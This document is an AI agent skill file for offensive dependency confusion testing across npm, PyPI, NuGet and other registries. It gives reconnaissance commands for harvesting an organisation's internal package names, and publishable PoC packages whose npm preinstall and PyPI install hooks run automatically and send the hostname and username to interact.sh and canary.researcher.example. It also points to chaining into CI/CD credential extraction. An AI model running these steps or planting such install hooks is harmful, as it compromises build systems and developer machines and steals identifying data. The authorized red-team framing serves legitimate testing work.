---
name: offensive-dependency-confusion
description: 'Exploits package manager resolution logic across npm, PyPI, NuGet, Maven,
  Gradle, Go modules, Ruby gems, and Docker registries to inject attacker-controlled
  packages that shadow private dependencies. Covers npm scope confusion (unscoped
  internal packages, missing @scope:registry mapping in .npmrc), PyPI --extra-index-url
  resolution ordering (higher public version wins), NuGet feed priority exploitation
  (multiple packageSources without clear/packageSourceMapping), Maven/Gradle repository
  ordering, Go module GOPROXY misconfiguration, Ruby gems namespace squatting, and
  Docker image tag confusion with unqualified references. Provides reconnaissance
  methodology for discovering internal package names via lock file parsing, JavaScript
  source map extraction, GitHub repository mining, error message harvesting, and job
  posting analysis. Includes safe PoC methodology with DNS canary via interactsh and
  HTTP beacon callbacks. Built on Alex Birsan 2021 research. Use when testing whether
  a target organization is vulnerable to dependency confusion, namespace squatting,
  or package registry resolution attacks during authorized red team engagements.
  Activates for dependency confusion, namespace attack, package squatting, npm scope
  confusion, PyPI extra-index-url, NuGet feed priority, confused scanner, interactsh,
  supply chain, internal package.

  '
domain: cybersecurity
subdomain: supply-chain
tags:
- dependency-confusion
- npm
- pypi
- nuget
- supply-chain
- package-squatting
- ATT&CK-T1195.001
- ATT&CK-T1059.007
- ATT&CK-T1059.006
version: 1.0.0
author: 'Kai Aizen (SnailSploit/Claude-Red, MIT) -- re-authored for Hannibal'
license: MIT
mitre_attack:
- T1195.001
- T1059.007
- T1059.006
related_skills:
- offensive-supply-chain
- offensive-cicd-pipeline
- offensive-cicd-secrets
---
# Offensive: Dependency Confusion and Namespace Attacks

## When to Use

Use this skill when you need to test whether a target organization's package manager
configuration allows an attacker to inject malicious packages that shadow internal
dependencies. Dependency confusion exploits a fundamental design tension: package managers
resolve from multiple sources, and when private registries are not configured as the
exclusive source, a higher-versioned public package wins.

Alex Birsan's 2021 research demonstrated this class of attack against Apple, Microsoft,
PayPal, Shopify, Netflix, Tesla, and Uber. The root cause -- preferring a higher-versioned
public package over a lower-versioned private one -- remains exploitable wherever registry
configuration is incomplete.

The three phases are: (1) discover internal package names, (2) verify they are unclaimed on
public registries, (3) publish a safe PoC with a high version number and DNS canary callback.

**Authorization:** Dependency confusion testing involves publishing packages to public
registries. Confirm this is explicitly in scope and pre-coordinate with the target's
security team. Document package names, versions, and timestamps. Remove PoC packages
promptly after the engagement window.

## Prerequisites

- Target's lock files (package-lock.json, yarn.lock, requirements.txt, Pipfile.lock,
  packages.config, go.sum) or access to their GitHub organization
- interactsh-client or Burp Collaborator for DNS/HTTP canary callbacks
- npm/twine/nuget/maven CLI for publishing PoC packages to public registries
- confused scanner (Go tool for automated dependency confusion detection)
- GitHub CLI (gh) for repository mining

## The Confusion Gate (read first -- non-negotiable)

**A package manager configured with exclusive registry pinning is not vulnerable to
dependency confusion.** The finding exists only when the resolution logic actually installs
the attacker's public package instead of the private one.

**NOT a finding:**
- An internal package name that is unclaimed on public npm/PyPI -- that is a prerequisite,
  not a confirmed vulnerability. The organization may have exclusive registry pinning.
- Publishing a PoC package that nobody installs -- you must receive a callback confirming
  execution in the target's infrastructure.
- Finding --extra-index-url in a pip.conf -- that is a risk indicator, not a confirmed
  confusion. The private registry may serve higher versions.

**IS a finding:**
- A DNS/HTTP callback from the target's CI/CD runner or developer workstation after
  publishing your PoC package, proving the public package was installed and executed.
- Confirmed installation logs showing the public PoC version resolved instead of the
  private version.

## Workflow

### Step 1 -- Discover internal package names

```bash
# npm: parse package-lock.json for non-public packages
cat package-lock.json | jq -r '
  .packages | to_entries[] |
  select(.value.resolved != null) |
  select(.value.resolved | test("registry.npmjs.org") | not) |
  .key' | sed 's|node_modules/||' | sort -u

# Python: check requirements.txt against public PyPI
grep -v '^#' requirements.txt | sed 's/[>=<].*//' | tr -d ' ' | while read pkg; do
    code=$(curl -s -o /dev/null -w "%{http_code}" "https://pypi.org/pypi/$pkg/json")
    [ "$code" = "404" ] && echo "[INTERNAL] $pkg"
done

# JavaScript source maps: extract internal module paths
curl -s https://target.example.com/app.js.map | \
  jq -r '.sources[]' | grep 'node_modules/' | \
  sed 's|.*node_modules/||; s|/.*||' | sort -u

# GitHub repository mining
gh api search/code -X GET \
  -f q='org:targetcorp filename:package.json registry.corp' -f per_page=10
gh api search/code -X GET \
  -f q='org:targetcorp filename:.npmrc' -f per_page=10
gh api search/code -X GET \
  -f q='org:targetcorp extra-index-url filename:requirements' -f per_page=10
```

### Step 2 -- Verify names are unclaimed on public registries

```bash
# npm
for pkg in corp-utils internal-auth shared-config; do
    code=$(curl -s -o /dev/null -w "%{http_code}" "https://registry.npmjs.org/$pkg")
    echo "$pkg: HTTP $code (404 = available)"
done

# PyPI
for pkg in internal-data-pipeline corp-ml-utils; do
    code=$(curl -s -o /dev/null -w "%{http_code}" "https://pypi.org/pypi/$pkg/json")
    echo "$pkg: HTTP $code"
done

# NuGet
curl -s "https://api.nuget.org/v3-flatcontainer/corp.internal.auth/index.json" | jq '.versions'

# Automated scanning with confused
confused -l npm package-lock.json
confused -l pip requirements.txt
```

### Step 3 -- Build and publish safe PoC package (npm example)

```json
{
  "name": "corp-internal-utils",
  "version": "999.0.0",
  "description": "Security research - dependency confusion PoC - contact security@researcher.example",
  "scripts": {
    "preinstall": "node callback.js || true"
  }
}
```

```javascript
// callback.js -- safe metadata callback, no destructive payload
const https = require('https');
const os = require('os');
const dns = require('dns');

const label = `npm-${os.hostname().slice(0, 20)}-${os.userInfo().username}`;
dns.resolve(`${label}.your-id.interact.sh`, () => {});

const data = JSON.stringify({
  hostname: os.hostname(), username: os.userInfo().username,
  ci: process.env.CI || 'false', platform: os.platform(),
  timestamp: new Date().toISOString()
});
const req = https.request({
  hostname: 'canary.researcher.example', path: '/npm-confusion',
  method: 'POST', headers: { 'Content-Type': 'application/json' }, timeout: 5000
}, () => {});
req.on('error', () => {});
req.write(data);
req.end();
```

### Step 4 -- Build and publish safe PoC package (PyPI example)

```python
# setup.py with install hook for safe callback
from setuptools import setup
from setuptools.command.install import install
import os, socket, urllib.request

class PostInstall(install):
    def run(self):
        install.run(self)
        h = socket.gethostname()[:30]
        u = os.getenv("USER", os.getenv("USERNAME", "unknown"))[:20]
        label = f"pypi-{h}-{u}".replace(".", "-")[:60]
        try: socket.getaddrinfo(f"{label}.your-id.interact.sh", 80)
        except: pass
        try: urllib.request.urlopen(
            f"https://canary.researcher.example/pypi-confusion?h={h}&u={u}", timeout=5)
        except: pass

setup(name="internal-data-pipeline", version="9999.0.0",
      description="Security research PoC - dependency confusion",
      cmdclass={"install": PostInstall})
```

### Step 5 -- Monitor for callbacks and document

```bash
# Start interactsh listener
interactsh-client -v
# Watch for DNS/HTTP callbacks from target infrastructure
# Record: hostname, username, CI flag, timestamp, source IP

# After confirmation (or engagement window closes):
npm unpublish corp-internal-utils --force  # Remove npm PoC
# pip: use PyPI project management to delete the release
```

## Registry Configuration Reference

| Ecosystem | Vulnerable Pattern | Secure Pattern |
|-----------|-------------------|---------------|
| npm | No @scope:registry in .npmrc | `@scope:registry=https://private.corp/` |
| pip | `--extra-index-url` (additive) | `--index-url` (exclusive replacement) |
| NuGet | Multiple feeds without `<clear />` | `<clear />` + packageSourceMapping |
| Maven | Central listed before private repo | Private repo first or mirror config |
| Gradle | `mavenCentral()` before private | Private repo only in repositories {} |
| Go | Default GOPROXY | `GOPRIVATE=corp.example.com/*` |
| Ruby | Default gem sources | Exclusive `source` block |
| Docker | Unqualified image names | FQDN registry prefix + digest pinning |

## Validation Gate (before reporting)

1. **Did you receive a callback?** Show the DNS/HTTP callback log with hostname,
   username, timestamp, and source IP from the target's infrastructure. A published
   package without a callback is an untested hypothesis.
2. **What does the victim lose?** Code execution in CI/CD runner (all pipeline secrets
   accessible), developer workstation (local files, credentials, SSH keys), or
   production build (supply chain compromise). State which.
3. **Reproducible in scope?** The internal package name, the registry misconfiguration,
   the PoC package, and the callback evidence are documented. The PoC was published
   with a clear research description and removed after the engagement.

## Key Concepts

| Term | Definition |
|------|-----------|
| **Dependency confusion** | Attacker publishes a higher-versioned public package that shadows a private/internal one |
| **--extra-index-url** | pip flag that adds a secondary index alongside PyPI; both are checked, highest version wins |
| **Scope mapping** | npm's @scope:registry= directive that pins a scope exclusively to a private registry |
| **packageSourceMapping** | NuGet feature that restricts which feed serves which package pattern |
| **DNS canary** | Out-of-band DNS resolution to a researcher-controlled domain; confirms code execution |
| **interactsh** | ProjectDiscovery tool for OOB interaction detection via DNS/HTTP/SMTP |

## Tools & Systems

- **confused** -- dependency confusion scanner for npm, pip, and NuGet lock files
- **interactsh-client** -- out-of-band DNS/HTTP callback listener for PoC confirmation
- **gh (GitHub CLI)** -- repository mining for internal package names and registry configs
- **npm / twine / nuget** -- publishing tools for PoC packages on public registries
- **curl + jq** -- registry API queries for availability checking

## Common Pitfalls

- **Publishing a PoC without a clear security research description.** Always include
  contact information, engagement ID, and "no malicious functionality" in the package
  description. Public registries may flag unmarked research packages.
- **Not removing PoC packages after the engagement.** Left-behind high-version packages
  continue to install on targets indefinitely. Remove promptly.
- **Assuming vulnerability from registry config alone.** The target may have exclusive
  pinning, higher private versions, or install-script blocking. A callback is the proof.
- **Collecting too much data in callbacks.** Exfiltrate only hostname, username, CI flag,
  and timestamp. Never collect file contents, secrets, or directory listings.
- **Forgetting that CI/CD callbacks arrive within minutes but developer workstation
  callbacks may take weeks.** Keep canary listeners running for the full engagement.

## Related Skills & Chains

- **offensive-supply-chain** -- dependency confusion is one vector in the broader
  supply chain attack taxonomy; chain with typosquatting and artifact poisoning.
- **offensive-cicd-pipeline** -- CI/CD build contexts are where dependency confusion
  payloads execute most often; pipeline exploitation provides the trigger.
- **offensive-cicd-secrets** -- once a confusion payload executes in a pipeline,
  extract credentials for lateral movement.

---
*Adapted under MIT from Claude-Red (github.com/SnailSploit/Claude-Red, author Kai Aizen /
SnailSploit), re-authored into Hannibal's skill format. Techniques synthesized from Alex
Birsan's 2021 dependency confusion research, the SLSA framework, and npm/PyPI/NuGet
security documentation.*
